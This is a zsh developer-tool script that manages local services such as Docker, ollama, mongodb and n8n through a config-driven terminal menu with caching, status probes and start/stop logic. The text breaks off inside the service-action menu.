#!/bin/zsh

# Colors — only when stdout is a TTY (or FORCE_COLOR is set) and NO_COLOR is
# unset, so `dev status | grep`, redirects to a file, and non-TTY callers (the
# MCP server, the overlay console) get clean, escape-free text. NO_COLOR wins.
if { [ -t 1 ] || [ -n "$FORCE_COLOR" ]; } && [ -z "$NO_COLOR" ]; then
    GREEN='\033[0;32m'
    RED='\033[0;31m'
    YELLOW='\033[1;33m'
    CYAN='\033[0;36m'
    BLUE='\033[0;34m'
    NC='\033[0m'
    BOLD='\033[1m'
    DIM='\033[2m'
else
    GREEN='' RED='' YELLOW='' CYAN='' BLUE='' NC='' BOLD='' DIM=''
fi

setopt NULL_GLOB 2>/dev/null

# Builtin epoch time + stat for the cache layer (no /usr/bin forks)
zmodload zsh/datetime 2>/dev/null
zmodload -F zsh/stat b:zstat 2>/dev/null

# Menus navigate by recursive calls; zsh's default FUNCNEST (700) would
# abort a long session, so give it plenty of headroom.
FUNCNEST=10000

# ───────────────────────────────────────────────
#  Configuration
# ───────────────────────────────────────────────
DEV_CONFIG_DIR="$HOME/.dev-env"
DEV_CONFIG="$DEV_CONFIG_DIR/config.json"
# :A resolves symlinks + absolutizes, so the installed `dev` symlink
# (~/.local/bin/dev -> .../tools/dev/dev.sh) still finds devtools.json next to the real script.
DEV_SCRIPT_DIR="${0:A:h}"
# This script's own path, captured at top level: inside a function zsh's $0 is
# the FUNCTION name, so `dev info`/`dev context` can't use $0 to re-invoke us.
DEV_SELF="${0:A}"

# Defaults (used if no config file exists)
DEV_PROJECTS="${DEV_PROJECTS:-$HOME/projects}"
DEV_TOOLS="${DEV_TOOLS:-$HOME/tools}"
DEV_CLOUD="${DEV_CLOUD:-$HOME/cloud}"
DEV_DEVTOOLS="${DEV_DEVTOOLS:-$DEV_SCRIPT_DIR/devtools.json}"
PORT_REGISTRY="$HOME/.dev_ports.json"
DEV_RECENT="$DEV_CONFIG_DIR/recent"
DEV_BACKUPS="$DEV_CONFIG_DIR/backups"

# Create config dir if missing
mkdir -p "$DEV_CONFIG_DIR" 2>/dev/null

# Service arrays (populated by config or defaults)
typeset -a SVC_NAMES SVC_TYPES SVC_PORTS SVC_CONTAINERS SVC_APPS SVC_DEPENDS SVC_CHECKS SVC_SHELLS SVC_LOGS SVC_START_CMDS SVC_STOP_CMDS

# Load config if it exists.
# Values are emitted via shlex.quote so quotes/$/backticks in any config field
# stay inert (no double-eval, no array-element shifting). A malformed config
# surfaces a warning instead of silently reverting to the 4 built-in defaults.
if [ -f "$DEV_CONFIG" ]; then
    _cfg_sh="$(python3 - "$DEV_CONFIG" <<'PYEOF'
import json, sys, os, shlex

try:
    with open(sys.argv[1]) as f:
        c = json.load(f)
except Exception as e:
    sys.stderr.write(f"dev: ignoring malformed {sys.argv[1]}: {e}\n")
    sys.exit(2)

def expand(p):
    return os.path.expanduser(p) if p else ""

# Directory config
if "projects_dir" in c: print(f'DEV_PROJECTS={shlex.quote(expand(c["projects_dir"]))}')
if "tools_dir" in c: print(f'DEV_TOOLS={shlex.quote(expand(c["tools_dir"]))}')
if "cloud_dir" in c: print(f'DEV_CLOUD={shlex.quote(expand(c["cloud_dir"]))}')
if "devtools_path" in c: print(f'DEV_DEVTOOLS={shlex.quote(expand(c["devtools_path"]))}')

# Services config
svcs = c.get("services", [])
keymap = {"NAMES":"name","TYPES":"type","PORTS":"port","CONTAINERS":"container",
          "APPS":"app","DEPENDS":"depends","CHECKS":"check","SHELLS":"shell",
          "LOGS":"log","START_CMDS":"start_cmd","STOP_CMDS":"stop_cmd"}
for field, key in keymap.items():
    vals = [str(s.get(key, "")) for s in svcs]
    if key == "log":   # a path — "~/..." (as in config.example.json) must expand
        vals = [expand(v) for v in vals]
    quoted = " ".join(shlex.quote(v) for v in vals)
    print(f'SVC_{field}=({quoted})')
PYEOF
)"
    if [ $? -eq 0 ]; then
        eval "$_cfg_sh"
    else
        echo "  ${YELLOW}dev: config at $DEV_CONFIG is invalid — using defaults${NC}" >&2
    fi
    unset _cfg_sh
fi

# Default services if none loaded from config.
# ollama is a `process` (run via `ollama serve`), NOT `brew`: `brew services
# start` would register it to auto-start on every login (against the no-auto-start
# / battery preference) and `brew services stop` doesn't touch an `ollama serve`
# started outside brew. As a process, start = `ollama serve` (backgrounded),
# stop = signal the process, and status = pgrep — matching how it actually runs.
if [ ${#SVC_NAMES[@]} -eq 0 ]; then
    SVC_NAMES=("docker" "ollama" "mongodb" "n8n")
    SVC_TYPES=("desktop" "process" "docker" "docker")
    SVC_PORTS=("" "11434" "27017" "5678")
    SVC_CONTAINERS=("" "" "mongodb" "n8n")
    SVC_APPS=("Docker" "" "" "")
    SVC_DEPENDS=("" "" "docker" "docker")
    SVC_CHECKS=("pgrep -x com.docker.backend" "pgrep -x ollama" "" "")
    SVC_SHELLS=("" "" "mongosh" "")
    SVC_LOGS=("" "$HOME/.ollama/logs/server.log" "" "")
    SVC_START_CMDS=("" "ollama serve" "" "")
    SVC_STOP_CMDS=("" "" "" "")
fi

# Initialize port registry — recreate it if missing OR corrupt (an interrupted
# write used to leave invalid JSON that broke every later registry read).
if [ ! -f "$PORT_REGISTRY" ] || ! python3 -c 'import json,sys; json.load(open(sys.argv[1]))' "$PORT_REGISTRY" 2>/dev/null; then
    echo '{}' > "$PORT_REGISTRY"
fi

# Helper: get service field by name
_svc_index() {
    local name="$1"
    for i in {1..${#SVC_NAMES[@]}}; do
        [ "${SVC_NAMES[$i]}" = "$name" ] && echo "$i" && return
    done
    echo ""
}

# ───────────────────────────────────────────────
#  Menu cache — keeps back/forward navigation snappy
#  _cached <key> <ttl-seconds> <command-string>  → result in $REPLY
#  Must be called from the current shell (not inside $(...)), since the
#  cache lives in shell globals.
# ───────────────────────────────────────────────
typeset -gA _CACHE _CACHE_TS
_DEV_CACHE_DIR="$DEV_CONFIG_DIR/cache"
mkdir -p "$_DEV_CACHE_DIR" 2>/dev/null

_cached() {
    local key="$1" ttl="$2" cmd="$3"
    local now=$EPOCHSECONDS
    local ts="${_CACHE_TS[$key]}"
    if [[ -n "$ts" ]] && (( now - ts < ttl )); then
        REPLY="${_CACHE[$key]}"
        return
    fi
    # Disk layer — survives across dev launches, so a fresh `dev` doesn't
    # re-pay slow probes (vercel whoami, aws sts, find scans, du, ...)
    local f="$_DEV_CACHE_DIR/${key//[^A-Za-z0-9._-]/_}"
    local -A _st
    if [[ -f "$f" ]] && zstat -H _st +mtime "$f" 2>/dev/null && (( now - _st[mtime] < ttl )); then
        REPLY="$(<"$f")"
        _CACHE[$key]="$REPLY"
        _CACHE_TS[$key]="${_st[mtime]}"
        return
    fi
    # pipefail so rc reflects a failing segment of a pipeline (most call sites
    # are pipelines) — otherwise a mid-pipeline failure with rc=0 from the last
    # segment (e.g. `ollama list | wc -l` → "0") gets persisted as truth.
    REPLY="$(eval "setopt localoptions pipefail; $cmd" 2>/dev/null)"
    local rc=$?
    _CACHE[$key]="$REPLY"
    _CACHE_TS[$key]=$now
    # Persist to disk only on success with output — a transient failure must
    # not stick across launches (memory still holds it for this session).
    # Unique tmp + rename so concurrent writers can never splice output.
    if (( rc == 0 )) && [[ -n "$REPLY" ]]; then
        local tf
        tf="$(mktemp "$f.XXXXXX" 2>/dev/null)" || return 0
        { print -r -- "$REPLY" > "$tf" 2>/dev/null && mv -f "$tf" "$f" 2>/dev/null } || rm -f "$tf" 2>/dev/null
    fi
    return 0
}

# Refresh the slow network caches in the background at TUI startup, so the
# Cloud menu never blocks on a cold vercel/aws fetch
_prewarm_net() {
    trap - INT TERM EXIT 2>/dev/null
    local f tf
    f="$_DEV_CACHE_DIR/cloud_vercel"
    if [[ ! -f "$f" ]] || (( EPOCHSECONDS - $(zstat +mtime "$f" 2>/dev/null || echo 0) >= 3600 )); then
        tf="$(mktemp "$f.XXXXXX" 2>/dev/null)" && {
            if vercel whoami > "$tf" 2>/dev/null && [[ -s "$tf" ]]; then
                mv -f "$tf" "$f" 2>/dev/null
            else
                rm -f "$tf" 2>/dev/null   # don't persist failures
            fi
        }
    fi
    f="$_DEV_CACHE_DIR/cloud_aws_id"
    if [[ ! -f "$f" ]] || (( EPOCHSECONDS - $(zstat +mtime "$f" 2>/dev/null || echo 0) >= 3600 )); then
        tf="$(mktemp "$f.XXXXXX" 2>/dev/null)" && {
            if aws sts get-caller-identity --query "Account" --output text > "$tf" 2>/dev/null && [[ -s "$tf" ]]; then
                mv -f "$tf" "$f" 2>/dev/null
            else
                rm -f "$tf" 2>/dev/null
            fi
        }
    fi
}

# Drop cached values (all, or those whose key starts with $1) — both layers
_cache_clear() {
    local k
    if [[ -n "$1" ]]; then
        for k in ${(k)_CACHE}; do
            [[ "$k" == ${1}* ]] && { unset "_CACHE[$k]"; unset "_CACHE_TS[$k]"; }
        done
        rm -f -- "$_DEV_CACHE_DIR/${1//[^A-Za-z0-9._-]/_}"*(N) 2>/dev/null
    else
        _CACHE=() _CACHE_TS=()
        rm -f -- "$_DEV_CACHE_DIR"/*(N) 2>/dev/null
    fi
}

# ───────────────────────────────────────────────
#  Spinner utility
# ───────────────────────────────────────────────
_spin_pid=""

_cleanup() {
    [ -n "$_spin_pid" ] && kill "$_spin_pid" 2>/dev/null && wait "$_spin_pid" 2>/dev/null
    _spin_pid=""
    # Only restore the cursor/clear the line for an interactive terminal —
    # otherwise these escape sequences pollute piped stdout (e.g. `dev info`
    # JSON, or the MCP server capturing output).
    if [ -t 1 ]; then
        printf "\r\033[K"
        tput cnorm 2>/dev/null
    fi
}
# EXIT runs cleanup; INT/TERM must actually terminate the process (they trigger
# EXIT, so _cleanup still runs). Without a fatal handler, a SIGTERM to a running
# TUI only aborts the current `read` — read as "back one level" — so the process
# survives and a supervisor/logout has to send one signal per menu depth.
trap _cleanup EXIT
trap 'exit 130' INT
trap 'exit 143' TERM

_spinner() {
    local msg="${1:-Loading}"
    local frames=("⠋" "⠙" "⠹" "⠸" "⠼" "⠴" "⠦" "⠧" "⠇" "⠏")
    local i=0
    tput civis 2>/dev/null
    while true; do
        printf "\r  ${CYAN}${frames[$((i % 10 + 1))]}${NC}  ${DIM}${msg}${NC}   "
        i=$((i + 1))
        sleep 0.08
    done
}

_spin_start() {
    [ ! -t 1 ] && return
    _spin_stop   # never leak a previous spinner
    _spinner "$1" &
    _spin_pid=$!
}

_spin_stop() {
    [ -z "$_spin_pid" ] && return
    kill "$_spin_pid" 2>/dev/null && wait "$_spin_pid" 2>/dev/null
    _spin_pid=""
    printf "\r\033[K"
    tput cnorm 2>/dev/null
}

# Instant feedback when entering a menu: paint the destination header right
# away and spin while the caller gathers data. menu() stops the spinner, so
# callers don't need to pair this with anything — but any branch that skips
# menu() (e.g. "service not running" screens) must call _spin_stop itself.
_menu_loading() {
    [ ! -t 1 ] && return
    clear
    echo ""
    echo "  ${BOLD}${CYAN}$1${NC}"
    echo "  ${BOLD}─────────────────────────────────────────────────────${NC}"
    _spin_start "loading"
}

# ───────────────────────────────────────────────
#  Generic menu renderer
#  Usage: SELECTED="" ; menu "Title" labels hints
#  After return, SELECTED holds the index (1-based) or "q" if quit
# ───────────────────────────────────────────────
SELECTED=""

# Join array elements with the menu field separator '|', neutralising any '|'
# inside a value (e.g. a git branch or directory name — refs legally allow it).
# menu() splits labels/hints back on '|' and callers index parallel
# label/hint/pid arrays in lockstep, so a stray '|' would shift every later row
# (and in the Ports menu could target the wrong PID). Sanitising here keeps the
# simple string protocol while making it robust to '|' in data.
_mjoin() {
    local IFS='|'
    local -a a=("${@//|//}")
    echo "${a[*]}"
}

menu() {
    local title="$1"
    shift
    local -a labels=("${(@)${(s:|:)1}}")
    shift
    local -a hints=("${(@)${(s:|:)1}}")
    shift

    # If the caller showed a loading screen, the data is ready now
    _spin_stop

    local total=${#labels[@]}
    [ $total -eq 0 ] && SELECTED="q" && return

    local sel=0

    # Cursor restore on interrupt is handled by the global _cleanup trap
    # (tput cnorm) — installing one here would clobber it.
    printf "\033[?25l"

    # When the list is taller than the terminal, render a fixed-height scrolling
    # window around the selection instead of the whole list — otherwise the first
    # paint scrolls the viewport and every `tput cup 3 0` redraw stacks offset,
    # duplicated copies of the menu.
    local rows=${LINES:-24}
    local maxvis=$(( rows - 5 ))    # 3 header lines + blank + footer
    (( maxvis < 3 )) && maxvis=3
    local windowed=0
    (( total > maxvis )) && windowed=1

    clear
    if [ $windowed -eq 0 ]; then
        echo ""
        echo "  ${BOLD}${CYAN}${title}${NC}"
        echo "  ${BOLD}─────────────────────────────────────────────────────${NC}"
    fi

    local redraw=0

    while true; do
        # Compute the visible slice [first, last). Non-windowed = whole list.
        local first=0 last=$total
        if [ $windowed -eq 1 ]; then
            first=$(( sel - maxvis / 2 ))
            (( first < 0 )) && first=0
            (( first > total - maxvis )) && first=$(( total - maxvis ))
            (( first < 0 )) && first=0
            last=$(( first + maxvis ))
            (( last > total )) && last=$total
        fi

        if [ $windowed -eq 1 ]; then
            # Header scrolls with the counter, so repaint it every frame.
            tput cup 0 0
            echo ""
            printf "  ${BOLD}${CYAN}%s${NC}  ${DIM}(%d/%d)${NC}\033[K\n" "$title" "$((sel + 1))" "$total"
            echo "  ${BOLD}─────────────────────────────────────────────────────${NC}\033[K"
        elif [ $redraw -eq 1 ]; then
            tput cup 3 0
        fi
        redraw=1

        for idx in {$((first + 1))..$last}; do
            local i=$((idx - 1))
            if [ $i -eq $sel ]; then
                printf "  ${BOLD}${GREEN}▸ %-20s${NC} %b\033[K\n" "${labels[$idx]}" "${hints[$idx]}"
            else
                printf "    ${DIM}%-20s${NC} %b\033[K\n" "${labels[$idx]}" "${hints[$idx]}"
            fi
        done

        printf "\033[K\n"
        printf "  ${DIM}↑↓${NC} navigate  ${DIM}→ enter${NC} open  ${DIM}← q${NC} back\033[K"

        local key=""
        # If the read fails (no terminal), quit rather than fake an Enter —
        # otherwise a headless run auto-selects menu items forever.
        read -rsk1 key 2>/dev/null || { SELECTED="q"; printf "\033[?25h"; return; }
        if [[ "$key" == $'\x1b' ]]; then
            local seq=""
            read -rsk1 -t 0.05 seq 2>/dev/null
            if [[ -z "$seq" ]]; then
                # Lone ESC = back (used to block forever waiting for more bytes)
                SELECTED="q"; printf "\033[?25h"; return
            fi
            if [[ "$seq" == "[" ]]; then
                local arrow=""
                read -rsk1 -t 0.05 arrow 2>/dev/null
                case "$arrow" in
                    A) sel=$(( (sel - 1 + total) % total )) ;;
                    B) sel=$(( (sel + 1) % total )) ;;
                    C) SELECTED=$((sel + 1)); printf "\033[?25h"; return ;;
                    D) SELECTED="q"; printf "\033[?25h"; return ;;
                esac
            fi
        elif [[ "$key" == $'\n' || "$key" == $'\r' || "$key" == "" ]]; then
            SELECTED=$((sel + 1))
            printf "\033[?25h"
            return
        elif [[ "$key" == "q" || "$key" == "Q" ]]; then
            SELECTED="q"
            printf "\033[?25h"
            return
        fi
    done
}

# ───────────────────────────────────────────────
#  Status helpers (config-driven)
# ───────────────────────────────────────────────
_svc_list() {
    echo "${SVC_NAMES[*]}" | sed 's/ /, /g'
}

_svc_probe() {
    local name="$1"
    local idx=$(_svc_index "$name")
    [ -z "$idx" ] && echo "off" && return

    local type="${SVC_TYPES[$idx]}"
    local check="${SVC_CHECKS[$idx]}"
    local container="${SVC_CONTAINERS[$idx]}"

    # Custom check command takes priority
    if [ -n "$check" ]; then
        eval "$check" >/dev/null 2>&1 && echo "on" || echo "off"
        return
    fi

    case "$type" in
        desktop)
            # Match the app bundle path, not a bare substring — `pgrep -f Docker`
            # would otherwise report "on" for an unrelated `vim Dockerfile`.
            local app="${SVC_APPS[$idx]}"
            pgrep -f "/Applications/${app}.app/" >/dev/null 2>&1 && echo "on" || echo "off"
            ;;
        docker)
            # Check if docker is running first, then check container
            pgrep -x "com.docker.backend" >/dev/null 2>&1 || { echo "off"; return; }
            docker ps --format '{{.Names}}' 2>/dev/null | grep -q "^${container}$" && echo "on" || echo "off"
            ;;
        brew)
            brew services list 2>/dev/null | grep "^${name}" | grep -q "started" && echo "on" || echo "off"
            ;;
        process)
            pgrep -x "$name" >/dev/null 2>&1 && echo "on" || echo "off"
            ;;
        *) echo "off" ;;
    esac
}

# Batched status snapshot for the TUI: one docker ps shared by all
# docker-type services. Menus call _svc_refresh (current shell) before
# rendering; svc_status then reads the snapshot instead of re-probing.
# One-shot CLI paths never populate it, so they keep probing live.
typeset -gA _SVC_STATE
_SVC_STATE_TS=""

_svc_refresh() {
    [[ "$1" != "force" && -n "$_SVC_STATE_TS" ]] && (( EPOCHSECONDS - _SVC_STATE_TS < 5 )) && return

    # Probe everything concurrently — total cost is the slowest single probe
    # (usually docker ps), not the sum of all of them
    local tmp=$(mktemp -d "${TMPDIR:-/tmp}/devsvc.XXXXXX") || return
    local i name docker_needed=""
    local -a pids=()

    for i in {1..${#SVC_NAMES[@]}}; do
        [ -z "${SVC_CHECKS[$i]}" ] && [ "${SVC_TYPES[$i]}" = "docker" ] && docker_needed=1
    done
    if [ -n "$docker_needed" ]; then
        { pgrep -x "com.docker.backend" >/dev/null 2>&1 && docker ps --format '{{.Names}}' 2>/dev/null > "$tmp/containers" } &
        pids+=($!)
    fi
    for i in {1..${#SVC_NAMES[@]}}; do
        name="${SVC_NAMES[$i]}"
        # Docker containers are resolved from the shared docker ps below
        [ -z "${SVC_CHECKS[$i]}" ] && [ "${SVC_TYPES[$i]}" = "docker" ] && continue
        { _svc_probe "$name" > "$tmp/$name" } &
        pids+=($!)
    done
    # Bounded wait — a wedged docker daemon (docker ps can hang 30s+ on a
    # broken socket) must never freeze the TUI; missing results read as off
    if [ ${#pids[@]} -gt 0 ]; then
        local deadline=$(( EPOCHREALTIME + 3.0 )) p alive
        while (( EPOCHREALTIME < deadline )); do
            alive=0
            for p in ${pids[@]}; do
                kill -0 $p 2>/dev/null && { alive=1; break }
            done
            (( alive )) || break
            sleep 0.05
        done
        for p in ${pids[@]}; do
            kill -0 $p 2>/dev/null && kill $p 2>/dev/null
        done
        wait ${pids[@]} 2>/dev/null
    fi

    local containers=""
    [ -f "$tmp/containers" ] && containers="$(<"$tmp/containers")"
    for i in {1..${#SVC_NAMES[@]}}; do
        name="${SVC_NAMES[$i]}"
        if [ -z "${SVC_CHECKS[$i]}" ] && [ "${SVC_TYPES[$i]}" = "docker" ]; then
            print -r -- "$containers" | grep -q "^${SVC_CONTAINERS[$i]}$" && _SVC_STATE[$name]="on" || _SVC_STATE[$name]="off"
        elif [ -s "$tmp/$name" ]; then
            _SVC_STATE[$name]="$(<"$tmp/$name")"
        else
            _SVC_STATE[$name]="off"
        fi
    done
    rm -rf "$tmp"
    _SVC_STATE_TS=$EPOCHSECONDS
}

svc_status() {
    if [ -n "${_SVC_STATE[$1]}" ]; then
        echo "${_SVC_STATE[$1]}"
        return
    fi
    _svc_probe "$1"
}

# Run a command with a hard timeout. Output lands in $REPLY. Returns 1 on
# timeout, otherwise the wrapped command's own exit status — so callers can tell
# a real failure (e.g. `docker stop` on a missing container) from success.
# Keeps action guards from hanging on a wedged docker daemon.
_bounded_out() {
    local secs="$1"; shift
    local f=$(mktemp "${TMPDIR:-/tmp}/devbound.XXXXXX") || { REPLY=""; return 1 }
    { "$@" > "$f" 2>/dev/null } &
    local pid=$! deadline=$(( EPOCHREALTIME + secs ))
    while kill -0 $pid 2>/dev/null && (( EPOCHREALTIME < deadline )); do
        sleep 0.05
    done
    if kill -0 $pid 2>/dev/null; then
        kill $pid 2>/dev/null; wait $pid 2>/dev/null
        rm -f "$f"; REPLY=""
        return 1
    fi
    wait $pid 2>/dev/null
    local rc=$?
    REPLY="$(<"$f")"
    rm -f "$f"
    return $rc
}

# Live probe with a 3s cap; prints "timeout" when the probe hangs
_svc_probe_bounded() {
    if _bounded_out 3 _svc_probe "$1"; then
        echo "${REPLY:-off}"
    else
        echo "timeout"
    fi
}

dot() {
    [ "$1" = "on" ] && echo "${GREEN}●${NC}" || echo "${RED}●${NC}"
}

# ───────────────────────────────────────────────
#  Service actions (config-driven)
# ───────────────────────────────────────────────
start_service() {
    local name="$1"
    if [ -z "$name" ]; then
        echo "  ${RED}Usage:${NC} dev start <service>"
        echo "  ${DIM}Services: $(_svc_list), all${NC}"
        return 2
    fi

    if [ "$name" = "all" ]; then
        local _all=0
        for s in "${SVC_NAMES[@]}"; do start_service "$s" || _all=1; done
        return $_all
    fi

    local idx=$(_svc_index "$name")
    if [ -z "$idx" ]; then
        echo "  ${RED}Unknown service:${NC} $name"
        echo "  ${DIM}Services: $(_svc_list), all${NC}"
        return 2
    fi

    local type="${SVC_TYPES[$idx]}"
    local port="${SVC_PORTS[$idx]}"
    local container="${SVC_CONTAINERS[$idx]}"
    local app="${SVC_APPS[$idx]}"
    local depends="${SVC_DEPENDS[$idx]}"
    local start_cmd="${SVC_START_CMDS[$idx]}"

    # Start dependency first — probe live, never the menu snapshot, or a
    # stale "off" here would pkill/restart a dependency we just started
    [ -n "$depends" ] && [ "$(_svc_probe_bounded "$depends")" = "off" ] && start_service "$depends"

    local _cur="$(_svc_probe_bounded "$name")"
    if [ "$_cur" = "on" ]; then
        echo "${CYAN}  ${name} already running${NC}"
        return 0
    elif [ "$_cur" = "timeout" ]; then
        # Unknown state — starting blind could pkill a live desktop app
        echo "${RED}  ${name}: status check timed out (daemon stuck?) — try: dev restart ${name}${NC}"
        return 1
    fi

    echo "${YELLOW}  Starting ${name}...${NC}"

    local _rc=0
    case "$type" in
        desktop)
            # Anchor to the app bundle path so we can't SIGTERM an unrelated
            # process that merely has the app name in its command line
            # (e.g. `vim Dockerfile`). Service was just probed off, so this
            # only reaps a genuine zombie of the app itself.
            pkill -f "/Applications/${app}.app/" 2>/dev/null; sleep 1
            open "/Applications/${app}.app"
            # Wait for readiness (docker-specific: check docker ps)
            if [ "$name" = "docker" ]; then
                local ready=0 total=60 sec=0
                while [ $sec -lt $total ]; do
                    if docker ps &>/dev/null; then ready=1; break; fi
                    sec=$((sec + 1))
                    print -Pn "\r  Waiting... %F{yellow}${sec}s / ${total}s%f   "
                    sleep 1
                done
                echo ""
                if [ "$ready" = "1" ]; then echo "${GREEN}  ${name} is ready${NC}"; else echo "${RED}  Timed out${NC}"; _rc=1; fi
            else
                echo "${GREEN}  ${name} started${NC}"
            fi
            ;;
        brew)
            local port_info=""
            [ -n "$port" ] && port_info=" (localhost:${port})"
            if brew services start "$name" > /dev/null 2>&1; then
                echo "${GREEN}  ${name} started${port_info}${NC}"
            else
                echo "${RED}  failed to start ${name} (brew service '${name}' not installed?)${NC}"; _rc=1
            fi
            ;;
        docker)
            local port_info=""
            [ -n "$port" ] && port_info=" (localhost:${port})"
            if docker start "$container" > /dev/null 2>&1; then
                echo "${GREEN}  ${name} started${port_info}${NC}"
            else
                echo "${RED}  failed to start ${name} (container '${container}' missing? run: dev logs ${name})${NC}"; _rc=1
            fi
            ;;
        process)
            if [ -n "$start_cmd" ]; then
                eval "$start_cmd" > /dev/null 2>&1 &
                echo "${GREEN}  ${name} started${NC}"
            else
                echo "${RED}  No start command configured for ${name}${NC}"; _rc=1
            fi
            ;;
    esac

    # Verify it actually came up — honest exit code (also catches a service that
    # "started" then immediately died). Desktop ran its own readiness wait above,
    # so skip re-probing it. Mirrors stop_service: the final probe is the truth,
    # not the exit status of the launch command.
    if [ $_rc -eq 0 ] && [ "$type" != "desktop" ]; then
        local _w=0
        while [ $_w -lt 16 ] && [ "$(_svc_probe_bounded "$name")" != "on" ]; do
            sleep 0.5; _w=$((_w + 1))
        done
        if [ "$(_svc_probe_bounded "$name")" != "on" ]; then
            echo "${RED}  ${name} did not come up (see: dev logs ${name})${NC}"
            _rc=1
        fi
    fi
    return $_rc
}

# Every PID that IS this service, however it was launched — discovered from its
# configured listening port (whatever binds it is the service), its exact process
# name, and its app bundle. Config-driven (SVC_PORTS / SVC_NAMES / SVC_APPS), so
# it generalises to any service; no per-service hardcoding.
_svc_pids() {
    local idx="$1"
    local port="${SVC_PORTS[$idx]}" sname="${SVC_NAMES[$idx]}"
    local app="${SVC_APPS[$idx]}" stype="${SVC_TYPES[$idx]}"
    local -a raw=()
    [ -n "$port" ]  && raw+=(${(f)"$(lsof -tiTCP:"$port" -sTCP:LISTEN -nP 2>/dev/null)"})
    [ -n "$sname" ] && raw+=(${(f)"$(pgrep -x "$sname" 2>/dev/null)"})
    [ -n "$app" ]   && raw+=(${(f)"$(pgrep -f "/Applications/${app}.app/" 2>/dev/null)"})
    local -A seen; local -a out=(); local p
    for p in $raw; do
        [[ "$p" == <-> ]] || continue          # numeric only
        [ "$p" -le 1 ] && continue              # never PID 0/1
        [ "$p" = "$$" ] && continue             # never our own shell
        [ -n "${seen[$p]}" ] && continue
        seen[$p]=1
        # A non-docker service must never resolve to the Docker backend (a
        # mis-set port could otherwise tear down every container).
        if [ "$stype" != "docker" ]; then
            [[ "$(ps -p $p -o comm= 2>/dev/null)" == *com.docker.backend* ]] && continue
        fi
        out+=("$p")
    done
    echo "${out[@]}"
}

# Force-stop when the graceful stop didn't take: kill whatever is really running
# for this service, regardless of how it was started. Docker services get
# `docker kill`; everything else gets its resolved PIDs (TERM, then KILL).
_force_stop_service() {
    local idx="$1"
    local stype="${SVC_TYPES[$idx]}" container="${SVC_CONTAINERS[$idx]}"
    if [ "$stype" = "docker" ] && [ -n "$container" ]; then
        _bounded_out 15 docker kill "$container"
        return
    fi
    local -a pids=(${=$(_svc_pids $idx)})
    [ ${#pids} -eq 0 ] && return
    kill -TERM ${pids} 2>/dev/null
    local w=0 p
    while [ $w -lt 6 ]; do
        local -a alive=()
        for p in $pids; do kill -0 $p 2>/dev/null && alive+=($p); done
        [ ${#alive} -eq 0 ] && return
        sleep 0.25; w=$((w + 1))
    done
    for p in $pids; do kill -0 $p 2>/dev/null && kill -9 $p 2>/dev/null; done
}

stop_service() {
    local name="$1"
    if [ -z "$name" ]; then
        echo "  ${RED}Usage:${NC} dev stop <service>"
        echo "  ${DIM}Services: $(_svc_list), all${NC}"
        return 2
    fi

    if [ "$name" = "all" ]; then
        # Stop in reverse order
        local _all=0
        for ((i=${#SVC_NAMES[@]}; i>=1; i--)); do
            stop_service "${SVC_NAMES[$i]}" || _all=1
        done
        return $_all
    fi

    local idx=$(_svc_index "$name")
    if [ -z "$idx" ]; then
        echo "  ${RED}Unknown service:${NC} $name"
        echo "  ${DIM}Services: $(_svc_list), all${NC}"
        return 2
    fi

    local type="${SVC_TYPES[$idx]}"
    local container="${SVC_CONTAINERS[$idx]}"
    local app="${SVC_APPS[$idx]}"
    local stop_cmd="${SVC_STOP_CMDS[$idx]}"

    # Probe live (not the menu snapshot) — this guards an action.
    # On timeout we proceed: stopping is how you fix a wedged service,
    # and every stop path is harmless when the service is already off.
    if [ "$(_svc_probe_bounded "$name")" = "off" ]; then
        echo "${CYAN}  ${name} already stopped${NC}"
        return 0
    fi

    # 1) Graceful, type-appropriate stop (the "nice" way to ask it to quit).
    case "$type" in
        desktop)
            # If this desktop app is Docker Desktop, stop containers first so
            # they shut down cleanly before the VM goes away (config-driven off
            # the app name, not the service name).
            if [ "$app" = "Docker" ] && command -v docker >/dev/null 2>&1; then
                if _bounded_out 3 docker ps -q && [ -n "$REPLY" ]; then
                    _bounded_out 15 docker stop ${=REPLY}
                fi
            fi
            [ -n "$app" ] && osascript -e "quit app \"${app}\"" > /dev/null 2>&1
            ;;
        brew)    brew services stop "$name" > /dev/null 2>&1 ;;
        docker)  _bounded_out 15 docker stop "$container" ;;
        process)
            if [ -n "$stop_cmd" ]; then eval "$stop_cmd" > /dev/null 2>&1
            else pkill -x "$name" 2>/dev/null; fi
            ;;
    esac

    # 2) Wait for the probe to confirm it actually went down.
    local _w=0
    while [ $_w -lt 20 ] && [ "$(_svc_probe_bounded "$name")" != "off" ]; do
        sleep 0.5; _w=$((_w + 1))
    done

    # 3) Still up? Escalate generically — hunt down and kill whatever is really
    #    running for this service, no matter how it was launched — then re-wait.
    if [ "$(_svc_probe_bounded "$name")" != "off" ]; then
        _force_stop_service "$idx"
        _w=0
        while [ $_w -lt 16 ] && [ "$(_svc_probe_bounded "$name")" != "off" ]; do
            sleep 0.5; _w=$((_w + 1))
        done
    fi

    # 4) One honest report, based on the final probe — never the exit code of a
    #    stop command that may not have touched the real process.
    if [ "$(_svc_probe_bounded "$name")" = "off" ]; then
        echo "${GREEN}  ${name} stopped${NC}"
        return 0
    else
        echo "${RED}  ${name} could not be stopped — still running (see: dev status)${NC}"
        return 1
    fi
}

# ───────────────────────────────────────────────
#  Menu: Service action (start/stop/toggle)
# ───────────────────────────────────────────────
menu_service_action() {
    local svc="$1"
    _menu_loading "${svc}"
    _svc_refresh
    local s="${_SVC_STATE[$svc]:-off}"
    local dot_s=$(dot "$s")

    # Build dynamic menu based on service type
    local labels="Start|Stop|Restart|Logs"
    local hints="${GREEN}Start ${svc}${NC}|${RED}Stop ${svc}${NC}|${YELLOW}Restart ${svc}${NC}|${DIM}View recent logs${NC}"

    # Add Shell option for any docker service that has a container — driven by
    # config (SVC_SHELLS / SVC_CONTAINERS) rather than hardcoded names.
    local _sidx=$(_svc_index "$svc")
    local svc_shell="" svc_container=""
    [ -n "$_sidx" ] && { svc_shell="${SVC_SHELLS[$_sidx]}"; svc_container="${SVC_CONTAINERS[$_sidx]}"; }
    local has_shell=0
    if [ -n "$svc_container" ]; then
        labels+="|Shell"
        hints+="|${CYAN}${svc_shell:-sh} in ${svc_container}${NC}"
        has_shell=1
    fi

    menu "${svc} ${dot_s}" "$labels" "$hints"

    case $SELECTED in
        1) clear; echo ""; start_service "$svc"; _svc_refresh force; echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1; menu_services ;;
        2) clear; echo ""; stop_service "$svc"; _svc_refresh force; echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1; menu_services ;;
